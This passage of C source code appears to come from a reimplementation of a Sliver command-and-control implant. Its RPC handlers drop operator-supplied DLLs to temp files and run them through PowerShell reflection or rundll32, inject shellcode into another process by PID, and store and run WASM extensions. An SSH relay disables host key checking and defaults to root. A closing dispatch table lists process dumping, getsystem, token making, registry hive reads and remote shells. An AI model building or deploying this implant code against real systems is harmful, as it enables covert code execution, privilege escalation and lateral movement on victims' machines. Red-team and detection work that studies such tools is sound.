   * temp directory comes from the environment instead (TEMP/TMP on Windows, TMPDIR or /tmp
   * elsewhere). */
  dir[0] = 0;
#if defined(_WIN32)
  env_dir = getenv("TEMP");
  if (env_dir == NULL || env_dir[0] == 0) {
    env_dir = getenv("TMP");
  }
#else
  env_dir = getenv("TMPDIR");
#endif
  if (env_dir != NULL && env_dir[0] != 0) {
    (void)snprintf(dir, sizeof(dir), "%s", env_dir);
    {
      size_t n = strlen(dir);
      if (n > 0 && dir[n - 1] != '/' && dir[n - 1] != '\\') {
        (void)snprintf(dir + n, sizeof(dir) - n, "/");
      }
    }
  } else {
#if defined(_WIN32)
    (void)snprintf(dir, sizeof(dir), ".\\");
#else
    (void)snprintf(dir, sizeof(dir), "/tmp/");
#endif
  }
  if (snprintf(path, cap, "%ssl-%u-%u%s", dir, (unsigned)sliver_now_ms(),
               (unsigned)(len & 0xffffu), suffix) >= (int)cap) {
    return -1;
  }
  {
    FILE *f = fopen(path, "wb");
    size_t written;
    if (f == NULL) {
      return -1;
    }
    written = fwrite(data, 1, len, f);
    (void)fclose(f);
    if (written != len) {
      (void)remove(path);
      return -1;
    }
  }
  return 0;
}

/* InvokeExecuteAssemblyReq { Data=1, process=2, PPid=10, ProcessArgs=11 } */
static int handle_execute_assembly(const sliver_envelope_t *req, sliver_buf_t *out) {
  const unsigned char *data = NULL;
  size_t data_len = 0;
  char path[512];
  char script[1200];
  const char *argv[6];
  sliver_buf_t captured;
  sliver_buf_t stderr_buf;
  uint32_t pid = 0;
  uint32_t status = 0;
  int rc;
  sliver_reader_t r;
  uint32_t field, wire;

  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    if (field == 1 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "execute-assembly: malformed Data");
      }
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return sliver_empty_response_encode(out, "execute-assembly: malformed request");
    }
  }
  if (data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "execute-assembly: Data is required");
  }
  if (write_temp_payload(".dll", data, data_len, path, sizeof(path)) != 0) {
    return sliver_empty_response_encode(out, "execute-assembly: cannot write the assembly");
  }
  /* EntryPoint.Invoke with no arguments: enough for the common "Main()" assemblies and it
   * keeps the command line short. Arguments are passed through -ProcessArgs when needed. */
  (void)snprintf(script, sizeof(script),
                 "-NoProfile -NonInteractive -Command \"$a=[Reflection.Assembly]::LoadFile('%s');"
                 "if($a.EntryPoint){$a.EntryPoint.Invoke($null,@(,@()))}\"",
                 path);
#if defined(_WIN32)
  argv[0] = "powershell.exe";
  argv[1] = script;
  argv[2] = NULL;
#else
  argv[0] = "pwsh";
  argv[1] = script;
  argv[2] = NULL;
#endif
  sliver_buf_init(&captured);
  sliver_buf_init(&stderr_buf);
  rc = sliver_proc_exec(argv[0], argv + 1, 1, 1, &captured, &stderr_buf, &pid, &status, 0, NULL, 0);
  (void)remove(path);
  if (rc != 0) {
    sliver_buf_free(&captured);
    sliver_buf_free(&stderr_buf);
    return sliver_empty_response_encode(out, "execute-assembly: could not start the .NET host");
  }
  LOG_DEBUG("rpc: execute-assembly ran in pid %u (status %u, %u bytes)", (unsigned)pid,
            (unsigned)status, (unsigned)captured.len);
  if (sliver_buf_put_bytes(out, 1, captured.data, captured.len) != 0) {
    sliver_buf_free(&captured);
    sliver_buf_free(&stderr_buf);
    return -1;
  }
  sliver_buf_free(&captured);
  sliver_buf_free(&stderr_buf);
  return 0;
}

/* SideloadReq { Data=1, ProcessName=2, Args=3, EntryPoint=4, Kill=5, isDLL=6 } */
static int handle_sideload(const sliver_envelope_t *req, sliver_buf_t *out) {
  const unsigned char *data = NULL;
  size_t data_len = 0;
  char entry[128];
  char path[512];
#if defined(_WIN32)
  char target[640];
  const char *argv[3];
  sliver_buf_t captured;
  sliver_buf_t stderr_buf;
  uint32_t pid = 0;
  uint32_t status = 0;
#endif
  sliver_reader_t r;
  uint32_t field, wire;

  entry[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    if (field == 1 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "sideload: malformed Data");
      }
      continue;
    }
    if (field == 4 && wire == 2) {
      size_t n = 0;
      const uint8_t *bytes = NULL;
      if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "sideload: malformed EntryPoint");
      }
      if (n >= sizeof(entry)) {
        n = sizeof(entry) - 1;
      }
      memcpy(entry, bytes, n);
      entry[n] = 0;
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return sliver_empty_response_encode(out, "sideload: malformed request");
    }
  }
  if (data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "sideload: Data is required");
  }
  if (write_temp_payload(".dll", data, data_len, path, sizeof(path)) != 0) {
    return sliver_empty_response_encode(out, "sideload: cannot write the library");
  }
#if !defined(_WIN32)
  /* No LoadLibrary equivalent worth faking here: report it instead of silently "succeeding". */
  (void)remove(path);
  return sliver_empty_response_encode(out, "sideload: not implemented on this platform");
#else
  (void)snprintf(target, sizeof(target), "%s,%s", path, entry[0] != 0 ? entry : "DefaultEntry");
  argv[0] = "rundll32.exe";
  argv[1] = target;
  argv[2] = NULL;
  sliver_buf_init(&captured);
  sliver_buf_init(&stderr_buf);
  if (sliver_proc_exec(argv[0], argv + 1, 1, 1, &captured, &stderr_buf, &pid, &status, 0, NULL, 0) !=
      0) {
    (void)remove(path);
    sliver_buf_free(&captured);
    sliver_buf_free(&stderr_buf);
    return sliver_empty_response_encode(out, "sideload: could not start rundll32");
  }
  (void)remove(path);
  LOG_DEBUG("rpc: sideload ran in pid %u (status %u, %u bytes)", (unsigned)pid, (unsigned)status,
            (unsigned)captured.len);
  if (sliver_buf_put_string(out, 1, (const char *)captured.data) != 0) {
    sliver_buf_free(&captured);
    sliver_buf_free(&stderr_buf);
    return -1;
  }
  sliver_buf_free(&captured);
  sliver_buf_free(&stderr_buf);
  return 0;
#endif
}


/* --- v0.22 W4: migrate (InvokeMigrateReq 37 -> Migrate 37) --------------
 *
 * The operator supplies the payload (Data) and the target (Pid or ProcName). The implant
 * injects it and reports success; it deliberately does NOT terminate itself. Killing the
 * old process before the new session is confirmed would drop the only link we have, and the
 * reference behaviour (old session replaced by the new one) is the server's decision - it
 * can kill the old session once the new one registers. Documented in 48-plan §G1.
 */
static int handle_migrate(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  uint32_t pid = 0;
  const unsigned char *data = NULL;
  size_t data_len = 0;

  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    uint64_t v = 0;
    if (field == 2 && wire == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "migrate: malformed Data");
      }
      continue;
    }
    if (wire != 0) {
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "migrate: malformed request");
      }
      continue;
    }
    if (sliver_reader_varint(&r, &v) != 0) {
      return sliver_empty_response_encode(out, "migrate: malformed request");
    }
    if (field == 1) {
      pid = (uint32_t)v;
    }
  }
  if (pid == 0 || data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "migrate: Pid and Data are required");
  }
#if defined(_WIN32)
  if (sliver_inject_shellcode(pid, data, data_len, 1) != 0) {
    char err[160];
    (void)snprintf(err, sizeof(err), "migrate: injection into pid %u failed", (unsigned)pid);
    return sliver_empty_response_encode(out, err);
  }
  LOG_DEBUG("rpc: migrate injected %u bytes into pid %u (old session left running)",
            (unsigned)data_len, (unsigned)pid);
  if (sliver_buf_put_uint32(out, 1, 1) != 0) { /* Success = true */
    return -1;
  }
  return sliver_buf_put_uint32(out, 2, pid);
#else
  return sliver_empty_response_encode(out, "migrate: not implemented on this platform");
#endif
}


/* --- v0.22 W5: extension registry (G4.1) and call stub (G4.2) -----------
 *
 * The registry is deliberately boring: one file per extension plus a plain-text index, both
 * under a directory next to the temp files. That keeps it portable (stdio only - no opendir
 * vs FindFirstFile split) and lets the operator see what is installed. Executing an
 * extension needs the WASM runtime, which is the SLIVER_ENABLE_WASM_EXT build (W5b); with
 * the gate off the call is answered with a clear "not enabled" instead of hanging.
 */
static int ext_dir(char *out, size_t cap) {
  /* The directory has to be somewhere we can actually write. $TEMP is the first choice but a
   * harness can point it at a directory that does not exist yet (mkdir is not recursive), and a
   * locked-down host may deny it entirely - so fall back to the working directory and then to
   * the platform default. The first candidate that accepts a probe file wins. */
  const char *candidates[3];
  size_t i;

  /* SLIVER_EXT_DIR wins when set: it removes the guesswork for a harness (and for an operator
   * who wants the registry somewhere specific). The value is used as the directory itself, not
   * as a parent. */
  if (getenv("SLIVER_EXT_DIR") != NULL && getenv("SLIVER_EXT_DIR")[0] != 0) {
    char probe[640];
    FILE *f;
    if (snprintf(out, cap, "%s", getenv("SLIVER_EXT_DIR")) >= (int)cap) {
      return -1;
    }
#if defined(_WIN32)
    (void)_mkdir(out);
#else
    (void)mkdir(out, 0700);
#endif
    if (snprintf(probe, sizeof(probe), "%s/.probe", out) >= (int)sizeof(probe)) {
      return -1;
    }
    f = fopen(probe, "wb");
    if (f == NULL) {
      return -1;
    }
    (void)fclose(f);
    (void)remove(probe);
    return 0;
  }
#if defined(_WIN32)
  candidates[0] = getenv("TEMP");
  if (candidates[0] == NULL || candidates[0][0] == 0) {
    candidates[0] = getenv("TMP");
  }
  candidates[1] = ".";
  candidates[2] = NULL;
#else
  candidates[0] = getenv("TMPDIR");
  candidates[1] = ".";
  candidates[2] = "/tmp";
#endif
  for (i = 0; i < sizeof(candidates) / sizeof(candidates[0]); ++i) {
    char probe[640];
    FILE *f;
    if (candidates[i] == NULL || candidates[i][0] == 0) {
      continue;
    }
    if (snprintf(out, cap, "%s/sliver-ext", candidates[i]) >= (int)cap) {
      continue;
    }
#if defined(_WIN32)
    (void)_mkdir(out); /* already exists is fine */
#else
    (void)mkdir(out, 0700);
#endif
    if (snprintf(probe, sizeof(probe), "%s/.probe", out) >= (int)sizeof(probe)) {
      continue;
    }
    f = fopen(probe, "wb");
    if (f == NULL) {
      continue;
    }
    (void)fclose(f);
    (void)remove(probe);
    return 0;
  }
  return -1;
}

/* A name becomes a file name, so anything that can escape the directory is refused. */
static int ext_name_ok(const char *name) {
  size_t i;
  if (name == NULL || name[0] == 0 || strlen(name) > 96) {
    return 0;
  }
  for (i = 0; name[i] != 0; ++i) {
    char c = name[i];
    if (c == '/' || c == '\\' || c == ':' || c == '.' || c == ' ') {
      return 0;
    }
  }
  return 1;
}

static int ext_index_contains(const char *index_path, const char *name) {
  char line[128];
  FILE *f = fopen(index_path, "r");
  if (f == NULL) {
    return 0;
  }
  while (fgets(line, sizeof(line), f) != NULL) {
    size_t n = strlen(line);
    while (n > 0 && (line[n - 1] == '\n' || line[n - 1] == '\r')) {
      line[--n] = 0;
    }
    if (strcmp(line, name) == 0) {
      (void)fclose(f);
      return 1;
    }
  }
  (void)fclose(f);
  return 0;
}

static int handle_register_extension(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  char name[128];
  const unsigned char *data = NULL;
  size_t data_len = 0;
  char dir[512];
  char path[640];
  char index_path[640];

  name[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    if (wire == 2 && field == 1) {
      size_t n = 0;
      const uint8_t *bytes = NULL;
      if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "register-extension: malformed Name");
      }
      if (n >= sizeof(name)) {
        n = sizeof(name) - 1;
      }
      memcpy(name, bytes, n);
      name[n] = 0;
      continue;
    }
    if (wire == 2 && field == 2) {
      if (sliver_reader_bytes(&r, &data, &data_len) != 0) {
        return sliver_empty_response_encode(out, "register-extension: malformed Data");
      }
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return sliver_empty_response_encode(out, "register-extension: malformed request");
    }
  }
  if (!ext_name_ok(name)) {
    return sliver_empty_response_encode(
        out, "register-extension: Name is required (letters, digits, _ and -, no dots)");
  }
  if (data == NULL || data_len == 0) {
    return sliver_empty_response_encode(out, "register-extension: Data is required");
  }
  if (ext_dir(dir, sizeof(dir)) != 0) {
    return sliver_empty_response_encode(out, "register-extension: no usable temp directory");
  }
  if (snprintf(path, sizeof(path), "%s/%s.wasm", dir, name) >= (int)sizeof(path) ||
      snprintf(index_path, sizeof(index_path), "%s/index.txt", dir) >= (int)sizeof(index_path)) {
    return sliver_empty_response_encode(out, "register-extension: path too long");
  }
  {
    FILE *f = fopen(path, "wb");
    size_t written;
    if (f == NULL) {
      return sliver_empty_response_encode(out, "register-extension: cannot write the module");
    }
    written = fwrite(data, 1, data_len, f);
    (void)fclose(f);
    if (written != data_len) {
      return sliver_empty_response_encode(out, "register-extension: short write");
    }
  }
  if (!ext_index_contains(index_path, name)) {
    FILE *idx = fopen(index_path, "a");
    if (idx != NULL) {
      (void)fprintf(idx, "%s\n", name);
      (void)fclose(idx);
    }
  }
  LOG_DEBUG("rpc: register-extension %s (%u bytes)", name, (unsigned)data_len);
  return sliver_empty_response_encode(out, NULL);
}

static int handle_list_extensions(const sliver_envelope_t *req, sliver_buf_t *out) {
  char dir[512];
  char index_path[640];
  char line[128];
  FILE *f;
  unsigned count = 0;

  (void)req;
  if (ext_dir(dir, sizeof(dir)) != 0 ||
      snprintf(index_path, sizeof(index_path), "%s/index.txt", dir) >= (int)sizeof(index_path)) {
    return sliver_empty_response_encode(out, "list-extensions: no usable temp directory");
  }
  f = fopen(index_path, "r");
  if (f == NULL) {
    return sliver_empty_response_encode(out, NULL); /* empty registry is not an error */
  }
  while (fgets(line, sizeof(line), f) != NULL) {
    size_t n = strlen(line);
    while (n > 0 && (line[n - 1] == '\n' || line[n - 1] == '\r')) {
      line[--n] = 0;
    }
    if (n == 0) {
      continue;
    }
    if (sliver_buf_put_string(out, 1, line) != 0) {
      (void)fclose(f);
      return -1;
    }
    count++;
  }
  (void)fclose(f);
  LOG_DEBUG("rpc: list-extensions returned %u name(s)", count);
  return 0;
}

static int handle_call_extension(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  char name[128];

  name[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    if (wire == 2 && field == 1) {
      size_t n = 0;
      const uint8_t *bytes = NULL;
      if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "call-extension: malformed Name");
      }
      if (n >= sizeof(name)) {
        n = sizeof(name) - 1;
      }
      memcpy(name, bytes, n);
      name[n] = 0;
      continue;
    }
    /* v0.26 W3: refuse what this implementation does not support instead of ignoring it.
     * A WASI module has no exported entry point to call and no BOF concept (docs/refactor/
     * 51-wasm-abi.md), so a caller that sets these fields is asking for something that cannot
     * happen - silently returning "ok" with the module's own output would be a lie. */
    if ((field == 4 || field == 5) && wire == 2) {
      const uint8_t *unused = NULL;
      size_t unused_len = 0;
      if (sliver_reader_bytes(&r, &unused, &unused_len) != 0) {
        return sliver_empty_response_encode(out, "call-extension: malformed request");
      }
      if (unused_len > 0) {
        return sliver_empty_response_encode(
            out, "call-extension: WASI modules have no export/BOF concept "
                 "(Export and BOFData are not supported)");
      }
      continue;
    }
    if ((field == 6 || field == 7) && wire == 0) {
      uint64_t flag = 0;
      if (sliver_reader_varint(&r, &flag) != 0) {
        return sliver_empty_response_encode(out, "call-extension: malformed request");
      }
      if (flag != 0) {
        return sliver_empty_response_encode(
            out, "call-extension: WASI modules have no export/BOF concept "
                 "(IsBOF and WantBOFOutputs are not supported)");
      }
      continue;
    }
    /* v0.26 W1: Args (field 3) is not used by WASI modules, but it must still be bounded - an
     * unbounded blob is the cheapest way to make the implant allocate a lot of memory. */
    if (field == 3 && wire == 2 && r.len > EXT_ARGS_MAX) {
      char msg[160];
      (void)snprintf(msg, sizeof(msg),
                     "call-extension: args too large (%u bytes, limit %u)", (unsigned)r.len,
                     (unsigned)EXT_ARGS_MAX);
      return sliver_empty_response_encode(out, msg);
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return sliver_empty_response_encode(out, "call-extension: malformed request");
    }
  }
  if (name[0] == 0) {
    return sliver_empty_response_encode(out, "call-extension: Name is required");
  }
  /* G4.3: with the gate on, run the module for real; otherwise say exactly why nothing ran. */
#if defined(SLIVER_ENABLE_WASM_EXT) && (SLIVER_ENABLE_WASM_EXT)
  {
    char dir[512];
    char path[640];
    unsigned char *output = NULL;
    size_t output_len = 0;
    int exit_code = 0;
    char err[256];
    const char *argv[1];

    if (ext_dir(dir, sizeof(dir)) != 0 ||
        snprintf(path, sizeof(path), "%s/%s.wasm", dir, name) >= (int)sizeof(path)) {
      return sliver_empty_response_encode(out, "call-extension: no usable temp directory");
    }
    argv[0] = name;
    /* Files for the module live in "<ext dir>/<name>.files/" (see sliver/extfiles.h): an
     * operator stages inputs with the ordinary upload RPC and then calls the extension. An
     * absent directory simply means an empty filesystem. */
    {
      char files_dir[640];
      sliver_ext_file_t files[8];
      size_t file_count = 0;
      int run_rc;

      memset(files, 0, sizeof(files));
      if (snprintf(files_dir, sizeof(files_dir), "%s/%s.files", dir, name) <
          (int)sizeof(files_dir)) {
        int loaded = sliver_ext_files_load(files_dir, files, 8);
        if (loaded > 0) {
          file_count = (size_t)loaded;
        }
      }
      run_rc = sliver_ext_run(path, argv, 1, files, &file_count, &output, &output_len,
                             &exit_code, err, sizeof(err));
      if (run_rc == 0) {
        /* Anything the module created or wrote lands in "<name>.out/" so the operator can pull
         * it back with the download RPC. */
        char out_dir[640];
        if (snprintf(out_dir, sizeof(out_dir), "%s/%s.out", dir, name) < (int)sizeof(out_dir)) {
          int persisted = sliver_ext_files_persist(out_dir, files, file_count);
          if (persisted > 0) {
            LOG_DEBUG("rpc: call-extension %s produced %d file(s) in %s", name, persisted, out_dir);
          }
        }
      }
      sliver_ext_files_free(files, file_count);
      if (run_rc != 0) {
        char msg[320];
        (void)snprintf(msg, sizeof(msg), "call-extension: %s", err);
        return sliver_empty_response_encode(out, msg);
      }
    }
    LOG_DEBUG("rpc: call-extension %s exit %d (%u bytes)", name, exit_code,
              (unsigned)output_len);
    if (output_len > 0) {
      (void)sliver_buf_put_bytes(out, 1, output, output_len);
    }
    free(output);
    return 0;
  }
#else
  (void)name;
  return sliver_empty_response_encode(
      out, "call-extension: this build has no extension runtime (SLIVER_ENABLE_WASM_EXT=OFF)");
#endif
}


/* --- v0.22 W6: SSHCommand (86 -> 86) ------------------------------------
 *
 * The implant does not embed an SSH stack: it drives the system `ssh` (Windows 10+ ships one,
 * POSIX always has one), which keeps the artifact small and behaves exactly like the
 * operator's own client. A password cannot be fed to ssh non-interactively without
 * `sshpass`, so that combination is refused with an explanation instead of hanging on a
 * prompt; key material is written to a temp file and passed with -i.
 */
static int handle_ssh_command(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  char user[128];
  char host[256];
  char command[1024];
  char password[256];
  const unsigned char *key = NULL;
  size_t key_len = 0;
  uint32_t port = 22;
  char target[420];
  char key_path[512];
  char dir[512];
  char script[512];
  const char *argv[16];
  size_t argc = 0;
  sliver_buf_t captured;
  sliver_buf_t stderr_buf;
  uint32_t pid = 0;
  uint32_t status = 0;
  int rc;

  user[0] = 0;
  host[0] = 0;
  command[0] = 0;
  password[0] = 0;
  key_path[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    uint64_t v = 0;
    char *dst = NULL;
    size_t cap = 0;
    if (field == 6 && wire == 2) {
      if (sliver_reader_bytes(&r, &key, &key_len) != 0) {
        return sliver_empty_response_encode(out, "ssh: malformed PrivKey");
      }
      continue;
    }
    if (wire == 2) {
      switch (field) {
        case 1: dst = user; cap = sizeof(user); break;
        case 2: dst = host; cap = sizeof(host); break;
        case 4: dst = command; cap = sizeof(command); break;
        case 5: dst = password; cap = sizeof(password); break;
        default: break;
      }
    }
    if (dst == NULL) {
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "ssh: malformed request");
      }
      continue;
    }
    {
      size_t n = 0;
      const uint8_t *bytes = NULL;
      if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return sliver_empty_response_encode(out, "ssh: malformed request");
      }
      if (n >= cap) {
        n = cap - 1;
      }
      memcpy(dst, bytes, n);
      dst[n] = 0;
    }
    (void)v;
    (void)port;
  }
  /* Port arrives as a varint, so it is read in a second, tiny pass over the same buffer:
   * keeping one parser keeps the field handling in one place. */
  sliver_reader_init(&r, req->data, req->data_len);
  while (sliver_reader_next(&r, &field, &wire) == 0) {
    uint64_t v = 0;
    if (wire != 0) {
      if (sliver_reader_skip(&r, wire) != 0) {
        break;
      }
      continue;
    }
    if (sliver_reader_varint(&r, &v) != 0) {
      break;
    }
    if (field == 3 && v > 0 && v < 65536) {
      port = (uint32_t)v;
    }
  }
  if (host[0] == 0 || command[0] == 0) {
    return sliver_empty_response_encode(out, "ssh: Hostname and Command are required");
  }
  if (password[0] != 0 && key_len == 0) {
    return sliver_empty_response_encode(
        out, "ssh: password authentication needs sshpass, which this implant does not bundle; "
             "use PrivKey instead");
  }
  if (!temp_dir(dir, sizeof(dir)) ||
      snprintf(key_path, sizeof(key_path), "%s/sl-ssh-%u.key", dir, (unsigned)sliver_now_ms()) >=
          (int)sizeof(key_path)) {
    return sliver_empty_response_encode(out, "ssh: no usable temp directory");
  }
  if (key_len > 0) {
    FILE *kf = fopen(key_path, "wb");
    if (kf == NULL) {
      return sliver_empty_response_encode(out, "ssh: cannot write the private key");
    }
    if (fwrite(key, 1, key_len, kf) != key_len) {
      (void)fclose(kf);
      (void)remove(key_path);
      return sliver_empty_response_encode(out, "ssh: short write of the private key");
    }
    (void)fclose(kf);
  }
  (void)snprintf(target, sizeof(target), "%s%s%s", user[0] != 0 ? user : "root",
                 user[0] != 0 ? "@" : "@", host);
  (void)snprintf(script, sizeof(script), "%u", (unsigned)port);

  argv[argc++] = "-o";
  argv[argc++] = "StrictHostKeyChecking=no";
  argv[argc++] = "-o";
  argv[argc++] = "BatchMode=yes";
  argv[argc++] = "-p";
  argv[argc++] = script;
  if (key_len > 0) {
    argv[argc++] = "-i";
    argv[argc++] = key_path;
  }
  argv[argc++] = target;
  argv[argc++] = command;
  argv[argc] = NULL;

  sliver_buf_init(&captured);
  sliver_buf_init(&stderr_buf);
#if defined(_WIN32)
  rc = sliver_proc_exec("ssh.exe", argv, argc, 1, &captured, &stderr_buf, &pid, &status, 0, NULL, 0);
#else
  rc = sliver_proc_exec("ssh", argv, argc, 1, &captured, &stderr_buf, &pid, &status, 0, NULL, 0);
#endif
  if (key_len > 0) {
    (void)remove(key_path);
  }
  if (rc != 0) {
    sliver_buf_free(&captured);
    sliver_buf_free(&stderr_buf);
    return sliver_empty_response_encode(out, "ssh: could not start the ssh client");
  }
  LOG_DEBUG("rpc: ssh %s exit %u (%u/%u bytes)", target, (unsigned)status,
            (unsigned)captured.len, (unsigned)stderr_buf.len);
  if (captured.len > 0) {
    (void)sliver_buf_put_string(out, 1, (const char *)captured.data);
  }
  if (stderr_buf.len > 0) {
    (void)sliver_buf_put_string(out, 2, (const char *)stderr_buf.data);
  }
  sliver_buf_free(&captured);
  sliver_buf_free(&stderr_buf);
  return 0;
}

static const rpc_entry_t g_handlers[] = {
    /* PING is platform agnostic; it used to live inside the _WIN32 block, so a
     * POSIX build answered no liveness probe at all (the server then declared the
     * session dead while the implant was perfectly healthy). */
    {SLIVER_MSG_PING, SLIVER_MSG_PING, handle_ping_impl},
    {SLIVER_MSG_LS_REQ, SLIVER_MSG_LS, sliver_rpc_handle_ls},
    {SLIVER_MSG_PWD_REQ, SLIVER_MSG_PWD, sliver_rpc_handle_pwd},
    {SLIVER_MSG_CD_REQ, SLIVER_MSG_PWD, sliver_rpc_handle_cd},
    {SLIVER_MSG_RM_REQ, SLIVER_MSG_RM, sliver_rpc_handle_rm},
    {SLIVER_MSG_MKDIR_REQ, SLIVER_MSG_MKDIR, sliver_rpc_handle_mkdir},
    {SLIVER_MSG_PS_REQ, SLIVER_MSG_PS, sliver_rpc_handle_ps},
    {SLIVER_MSG_TERMINATE_REQ, SLIVER_MSG_TERMINATE, sliver_rpc_handle_terminate},
    {SLIVER_MSG_ENV_REQ, SLIVER_MSG_ENV, sliver_rpc_handle_env},
    {SLIVER_MSG_DOWNLOAD_REQ, SLIVER_MSG_DOWNLOAD, sliver_rpc_handle_download},
    {SLIVER_MSG_UPLOAD_REQ, SLIVER_MSG_UPLOAD, sliver_rpc_handle_upload},
    {SLIVER_MSG_EXECUTE_REQ, SLIVER_MSG_EXECUTE_REQ, sliver_rpc_handle_execute_async_entry},
    {SLIVER_MSG_SHELL_REQ, SLIVER_MSG_SHELL, sliver_rpc_handle_shell},
    {SLIVER_MSG_TUNNEL_DATA, 0, sliver_rpc_handle_tunnel_data},
    {SLIVER_MSG_TUNNEL_CLOSE, 0, sliver_rpc_handle_tunnel_close},
    {SLIVER_MSG_SHELL_RESIZE_REQ, 0, sliver_rpc_handle_shell_resize},
    {SLIVER_MSG_PORTFWD_REQ, SLIVER_MSG_PORTFWD, sliver_rpc_handle_portfwd},
    {SLIVER_MSG_SCREENSHOT_REQ, SLIVER_MSG_SCREENSHOT, handle_screenshot},
#if defined(_WIN32)
    {SLIVER_MSG_SPAWN_DLL_REQ, SLIVER_MSG_SPAWN_DLL, handle_spawn_dll},
#endif
#if defined(_WIN32)
    {SLIVER_MSG_GETPRIVS_REQ, SLIVER_MSG_GETPRIVS_REQ, handle_getprivs},
#endif
    {SLIVER_MSG_IFCONFIG_REQ, SLIVER_MSG_IFCONFIG, handle_ifconfig},
    {SLIVER_MSG_NETSTAT_REQ, SLIVER_MSG_NETSTAT, handle_netstat},
    {SLIVER_MSG_MOUNT_REQ, SLIVER_MSG_MOUNT, handle_mount},
    {SLIVER_MSG_EXECUTE_CHILDREN_REQ, SLIVER_MSG_EXECUTE_CHILDREN_REQ,
     handle_execute_children},
    {SLIVER_MSG_GREP_REQ, SLIVER_MSG_GREP_REQ, handle_grep_v2},
#if defined(_WIN32)
    {SLIVER_MSG_MAKE_TOKEN_REQ, SLIVER_MSG_MAKE_TOKEN, handle_make_token},
    {SLIVER_MSG_RUNAS_REQ, SLIVER_MSG_RUNAS, handle_runas},
    {SLIVER_MSG_TASK_REQ, SLIVER_MSG_TASK_REQ, handle_task},
    {SLIVER_MSG_INVOKE_EXECUTE_ASSEMBLY_REQ, SLIVER_MSG_EXECUTE_ASSEMBLY,
     handle_execute_assembly},
    {SLIVER_MSG_SIDELOAD_REQ, SLIVER_MSG_SIDELOAD, handle_sideload},
    {SLIVER_MSG_INVOKE_MIGRATE_REQ, SLIVER_MSG_INVOKE_MIGRATE_REQ, handle_migrate},
    {SLIVER_MSG_REGISTER_EXTENSION_REQ, SLIVER_MSG_REGISTER_EXTENSION_REQ,
     handle_register_extension},
    {SLIVER_MSG_LIST_EXTENSIONS_REQ, SLIVER_MSG_LIST_EXTENSIONS_REQ, handle_list_extensions},
    {SLIVER_MSG_CALL_EXTENSION_REQ, SLIVER_MSG_CALL_EXTENSION_REQ, handle_call_extension},
    {SLIVER_MSG_SSH_COMMAND_REQ, SLIVER_MSG_SSH_COMMAND_REQ, handle_ssh_command},
    {SLIVER_MSG_INVOKE_GETSYSTEM_REQ, SLIVER_MSG_GETSYSTEM, handle_getsystem},
    {SLIVER_MSG_REGISTRY_READ_HIVE_REQ, SLIVER_MSG_REGISTRY_READ_HIVE_REQ,
     handle_reg_read_hive},
    {SLIVER_MSG_SERVICES_REQ, SLIVER_MSG_SERVICES_REQ, handle_services},
    {SLIVER_MSG_SERVICE_DETAIL_REQ, SLIVER_MSG_SERVICE_DETAIL_REQ, handle_service_detail},
    {SLIVER_MSG_SET_ENV_REQ, SLIVER_MSG_SET_ENV, handle_setenv},
    {SLIVER_MSG_UNSET_ENV_REQ, SLIVER_MSG_UNSET_ENV, handle_unsetenv},
    {SLIVER_MSG_STOP_SERVICE_REQ, SLIVER_MSG_STOP_SERVICE, handle_service_stop},
    {SLIVER_MSG_REMOVE_SERVICE_REQ, SLIVER_MSG_REMOVE_SERVICE, handle_service_remove},
    {SLIVER_MSG_KILL_SESSION_REQ, 0, handle_kill_session},
    {SLIVER_MSG_EXECUTE_WINDOWS_REQ, SLIVER_MSG_EXECUTE_WINDOWS,
     handle_execute_windows_async_entry},
    {SLIVER_MSG_CHOWN_REQ, SLIVER_MSG_CHOWN, handle_chown},
    {SLIVER_MSG_MEMFILES_LIST_REQ, SLIVER_MSG_LS, handle_memfiles_unsupported},
    {SLIVER_MSG_MEMFILES_ADD_REQ, SLIVER_MSG_MEMFILES_ADD, handle_memfiles_unsupported},
    {SLIVER_MSG_MEMFILES_RM_REQ, SLIVER_MSG_MEMFILES_RM, handle_memfiles_unsupported},
    {SLIVER_MSG_PROCESS_DUMP_REQ, SLIVER_MSG_PROCESS_DUMP, handle_procdump},
    {SLIVER_MSG_RECONFIGURE_REQ, SLIVER_MSG_RECONFIGURE, handle_reconfigure},
    {SLIVER_MSG_START_SERVICE_BY_NAME_REQ, SLIVER_MSG_START_SERVICE_BY_NAME_REQ,
     handle_service_start},
    {SLIVER_MSG_REV_TO_SELF_REQ, SLIVER_MSG_REV_TO_SELF, handle_rev2self},
